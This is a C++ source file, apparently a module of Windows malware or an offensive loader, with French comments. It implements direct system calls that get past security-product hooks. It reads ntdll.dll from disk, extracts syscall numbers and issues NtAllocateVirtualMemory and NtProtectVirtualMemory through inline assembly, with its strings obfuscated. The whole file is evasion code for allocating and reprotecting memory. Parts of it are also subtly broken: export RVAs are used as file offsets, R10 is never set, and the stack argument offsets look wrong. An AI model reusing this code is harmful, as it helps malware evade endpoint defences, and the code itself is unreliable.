#include "syscall.hpp"
#include "xstr.hpp"
#include <fstream>

namespace sc {

static std::vector<uint8_t> g_ntdll_disk;

static const std::vector<uint8_t>& get_ntdll() {
    if (g_ntdll_disk.empty()) {
        // Lit ntdll depuis le disque — pas la copie hookée en mémoire
        std::string path = XS("C:\\Windows\\System32\\ntdll.dll");
        std::ifstream f(path, std::ios::binary);
        g_ntdll_disk.assign(std::istreambuf_iterator<char>(f), {});
    }
    return g_ntdll_disk;
}

DWORD get_ssn(const char* func_name) {
    auto& ntdll = get_ntdll();
    if (ntdll.empty()) return 0xFFFFFFFF;

    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(ntdll.data());
    auto* nt  = reinterpret_cast<const IMAGE_NT_HEADERS*>(
        ntdll.data() + dos->e_lfanew);
    auto& exp_dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    auto* exp = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY*>(
        ntdll.data() + exp_dir.VirtualAddress);

    auto* names    = reinterpret_cast<const DWORD*>(ntdll.data() + exp->AddressOfNames);
    auto* ordinals = reinterpret_cast<const WORD*> (ntdll.data() + exp->AddressOfNameOrdinals);
    auto* funcs    = reinterpret_cast<const DWORD*>(ntdll.data() + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char* name = reinterpret_cast<const char*>(ntdll.data() + names[i]);
        if (strcmp(name, func_name) != 0) continue;
        const uint8_t* fn = ntdll.data() + funcs[ordinals[i]];
        // Stub: 4C 8B D1 B8 [SSN 4 bytes]
        if (fn[0]==0x4C && fn[1]==0x8B && fn[2]==0xD1 && fn[3]==0xB8)
            return *reinterpret_cast<const DWORD*>(fn + 4);
        return 0xFFFFFFFF;
    }
    return 0xFFFFFFFF;
}

// Stub assembleur inline x64 — appel syscall direct
// SSN passé dans RAX, args dans RCX/RDX/R8/R9/stack
static NTSTATUS raw_syscall(DWORD ssn,
                             HANDLE proc, PVOID* base,
                             ULONG_PTR zero, PSIZE_T size,
                             ULONG type, ULONG prot) {
    NTSTATUS status;
    __asm__ volatile (
        "mov %1, %%eax\n\t"   // SSN -> RAX
        "mov %2, %%rcx\n\t"   // proc -> RCX
        "mov %3, %%rdx\n\t"   // base -> RDX
        "mov %4, %%r8\n\t"    // zero -> R8
        "mov %5, %%r9\n\t"    // size -> R9
        // type et prot sur la stack (5ème et 6ème args)
        "subq $0x28, %%rsp\n\t"
        "movl %6, 0x20(%%rsp)\n\t"
        "movl %7, 0x28(%%rsp)\n\t"
        "syscall\n\t"
        "addq $0x28, %%rsp\n\t"
        "mov %%eax, %0\n\t"
        : "=r"(status)
        : "r"(ssn), "r"(proc), "r"(base), "r"(zero),
          "r"(size), "r"(type), "r"(prot)
        : "rax","rcx","rdx","r8","r9","r10","r11","memory"
    );
    return status;
}

LPVOID alloc(SIZE_T size, ULONG protect) {
    static DWORD ssn = get_ssn("NtAllocateVirtualMemory");
    if (ssn == 0xFFFFFFFF) {
        // Fallback VirtualAlloc si SSN introuvable
        return VirtualAlloc(nullptr, size,
                            MEM_COMMIT | MEM_RESERVE, protect);
    }
    PVOID base = nullptr;
    SIZE_T sz  = size;
    NTSTATUS st = raw_syscall(ssn,
                               GetCurrentProcess(), &base,
                               0, &sz,
                               MEM_COMMIT | MEM_RESERVE, protect);
    return (st == 0) ? base : nullptr;
}

bool protect(LPVOID addr, SIZE_T size, ULONG new_prot, PULONG old_prot) {
    static DWORD ssn = get_ssn("NtProtectVirtualMemory");
    if (ssn == 0xFFFFFFFF) {
        return VirtualProtect(addr, size, new_prot, reinterpret_cast<PDWORD>(old_prot)) != 0;
    }
    PVOID base = addr;
    SIZE_T sz  = size;
    // NtProtectVirtualMemory(proc, &base, &size, new_prot, old_prot)
    NTSTATUS st = raw_syscall(ssn,
                               GetCurrentProcess(),
                               reinterpret_cast<PVOID*>(&base),
                               reinterpret_cast<ULONG_PTR>(&sz),
                               reinterpret_cast<PSIZE_T>(old_prot),
                               new_prot, 0);
    return st == 0;
}

} // namespace sc